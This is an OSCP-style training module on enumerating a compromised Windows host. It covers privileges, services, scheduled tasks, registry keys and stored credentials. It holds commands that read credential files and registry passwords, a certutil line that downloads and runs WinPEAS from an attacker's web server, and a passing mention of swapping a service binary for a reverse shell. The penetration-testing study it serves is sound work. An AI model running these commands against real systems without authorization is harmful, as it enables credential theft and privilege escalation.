# Windows Host Enumeration

> **Difficulty:** Intermediate  
> **Prerequisites:** [01 - Windows Operating System Fundamentals](01-windows-fundamentals.md)  
> **Estimated Study Time:** 2.5 hours  
> **OSCP Relevance:** Critical (Systematic local Windows enumeration reveals privilege escalation paths and credentials)

---

## Learning Objectives
- [ ] Implement a structured, manual Windows host enumeration methodology.
- [ ] Audit user privileges, group memberships, and token rights (`whoami /all`).
- [ ] Enumerate services, scheduled tasks, registry run keys, and installed applications.
- [ ] Locate stored credentials in files, registry hives, and automation scripts.
- [ ] Utilize automated tools (WinPEAS) while maintaining manual verification capabilities.

---

## 1. What Is It?
Windows host enumeration is the disciplined, step-by-step discovery of system configuration, installed software, user rights, background services, and stored credentials on a compromised Windows machine. It bridges low-privilege initial access to elevated `SYSTEM` compromise.

## 2. Why Does It Matter?
Relying solely on automated scripts on Windows is risky: modern antivirus may detect or kill scripts, and massive script outputs often obscure subtle vulnerabilities. A methodical manual checklist ensures no escalation vectors are missed.

## 3. How Does It Work?
Structured Windows enumeration investigates six core areas:
```text
1. System & Architecture  (systeminfo, OS version, architecture, hotfixes)
2. Identity & Privileges  (whoami /all, local administrators, token rights)
3. Services & Tasks       (unquoted paths, weak binary perms, scheduled tasks)
4. Network & Connections  (ipconfig, route print, netstat -ano, arp -a)
5. Credential Locations   (unattend.xml, web.config, registry, SAM, history)
6. Software & Registry    (installed apps, AlwaysInstallElevated, run keys)
```

## 4. Technical Deep Dive
### Manual Enumeration Command Checklist
```cmd
:: 1. System Information
systeminfo
hostname

:: 2. User & Privileges
whoami /all
net user
net localgroup administrators

:: 3. Network Configuration & Active Connections
ipconfig /all
route print
netstat -ano | findstr /i "LISTENING"

:: 4. Services & Permissions
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\"
sc qc <ServiceName>
icacls "C:\Program Files\Path\To\binary.exe"

:: 5. Scheduled Tasks
schtasks /query /fo LIST /v | findstr /i "TaskName RunAs TaskToRun"

:: 6. Common Credential File Locations
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattended.xml
type C:\inetpub\wwwroot\web.config
dir /s /b C:\Users\*pass* C:\Users\*cred* C:\Users\*vnc*

:: 7. Registry Queries
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
```

### Staging Automated Scripts
When manual checks are complete, deploy WinPEAS:
```cmd
:: From Kali web server:
certutil -urlcache -f http://<kali_ip>/winPEASx64.exe winpeas.exe
winpeas.exe quiet cmd
```

## 5. Enumeration Perspective
In WinPEAS output, prioritize:
- **Red/Yellow Text**: Indicates known high-probability privilege escalation vectors.
- Service binaries residing in non-default directories (`C:\Program Files` third-party apps).
- Any credentials stored in Autologon registry keys or configuration files.

## 6. Attack Perspective
Host enumeration directly feeds privilege escalation: finding credentials in `Unattend.xml` allows logging in as administrator; finding a writable service binary allows replacing it with a reverse shell.

## 7. Defensive Perspective
Ensure systems are hardened according to CIS Benchmarks. Prevent storing cleartext passwords in unattended setup files or scripts. Use LAPS (Local Administrator Password Solution) to enforce unique, rotating administrator passwords on every host.

## 8. Real-World Example
On an OSCP Windows machine, searching the filesystem for `.xml` files revealed `C:\Windows\Panther\Unattend.xml`. Inside was an encoded base64 administrator password: `<AdministratorPassword><Value>cGFzc3dvcmQxMjM=</Value></AdministratorPassword>`. Decoding the string provided the root administrator password.

## 9. Practical Lab Exercise
- **Objective**: Execute a manual Windows host enumeration checklist.
- **Procedure**:
  1. Access a Windows lab machine via an interactive shell.
  2. Run the manual enumeration commands listed above.
  3. Record system version, privileges, and any discovered credentials.

## 10. Common Mistakes
- Running `winpeas.exe` before doing basic checks (`whoami /priv` and checking common credential files).
- Overlooking network connections on `127.0.0.1` that indicate internal administrative web portals.

## 11. Related Concepts
- [Windows Services & Registry](03-services.md)
- [Windows Privilege Escalation Techniques](06-windows-privesc.md)
- [Host Credential Discovery & Harvesting](../08-credentials/01-credential-discovery.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
To methodically discover local privilege escalation paths on Windows standalone and domain machines.
### Where does it appear during enumeration?
Immediately upon obtaining low-privilege access on Windows.
### How could it become part of an attack path?
Uncovering credentials or weak service configurations.
### Which later OSCP topic depends on it?
Windows privilege escalation and credential harvesting.

## 13. Key Takeaways
- Always run `whoami /all` and check `Panther\Unattend.xml`.
- Check internal listening ports with `netstat -ano`.
- Manually verify automated script outputs.

## 14. Knowledge Check
1. Where does Windows frequently leave unattended installation files containing cleartext passwords?
2. What command checks active TCP listening ports on Windows?

## Sources
- WinPEAS - Windows Privilege Escalation Awesome Script.
- OffSec PEN-200 Windows Host Enumeration.
